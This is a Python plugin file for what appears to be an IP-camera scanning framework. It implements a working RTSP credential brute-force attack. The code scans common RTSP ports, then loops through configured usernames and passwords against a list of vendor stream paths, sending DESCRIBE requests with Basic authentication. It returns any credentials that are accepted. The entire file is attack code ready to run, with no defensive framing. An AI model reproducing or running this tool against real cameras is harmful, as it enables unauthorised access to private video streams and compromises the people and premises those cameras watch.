"""RTSP Credential Brute Force for IP Cameras"""
import socket
import time

from loguru import logger

from .base import POCTemplate


class RTSPBruteForce(POCTemplate):

    def __init__(self, config):
        super().__init__(config)
        self.name = self.get_file_name(__file__)
        self.product = 'ipcamera'
        self.product_version = ''
        self.ref = ""
        self.level = POCTemplate.level.medium
        self.desc = """
        RTSP service brute force attack.
        Many IP cameras expose RTSP streams on port 554.
        """
        self.rtsp_ports = [554, 8554, 1554, 1935]

    def _rtsp_request(self, ip, port, path, user, password, timeout=3):
        """Send RTSP OPTIONS request with credentials"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            sock.connect((ip, port))

            # RTSP DESCRIBE request with Basic auth
            import base64
            auth = base64.b64encode(f"{user}:{password}".encode()).decode()
            request = (
                f"DESCRIBE rtsp://{ip}:{port}{path} RTSP/1.0\r\n"
                f"CSeq: 1\r\n"
                f"Authorization: Basic {auth}\r\n"
                f"\r\n"
            )
            sock.send(request.encode())
            response = sock.recv(1024).decode(errors='ignore')
            sock.close()

            # 200 = success, 401 = unauthorized
            if 'RTSP/1.0 200' in response:
                return True
            return False
        except Exception as e:
            logger.debug(f"RTSP error: {e}")
            return False

    def verify(self, ip, port=80):
        # Check common RTSP ports
        for rtsp_port in self.rtsp_ports:
            # Try to connect first
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                result = sock.connect_ex((ip, rtsp_port))
                sock.close()
                if result != 0:
                    continue
            except:
                continue

            # Try common RTSP paths
            paths = [
                '/live',
                '/live/0',
                '/live/1',
                '/stream1',
                '/stream2',
                '/h264',
                '/h264/ch1/main/av_stream',
                '/h264/ch1/sub/av_stream',
                '/video1',
                '/video2',
                '/cam/realmonitor?channel=1&subtype=0',
                '/cam/realmonitor?channel=1&subtype=1',
            ]

            for user in self.config.users:
                for password in self.config.passwords:
                    for path in paths:
                        if self._rtsp_request(ip, rtsp_port, path, user, password):
                            return ip, str(rtsp_port), self.product, str(user), str(password), f"{self.name}-port{rtsp_port}"

        return None

    def exploit(self, results):
        ip, port, product, user, password, vul = results
        # RTSP streams can't be easily snapshotted without ffmpeg
        # Just record the credentials
        return 0


POCTemplate.register_poc(RTSPBruteForce)
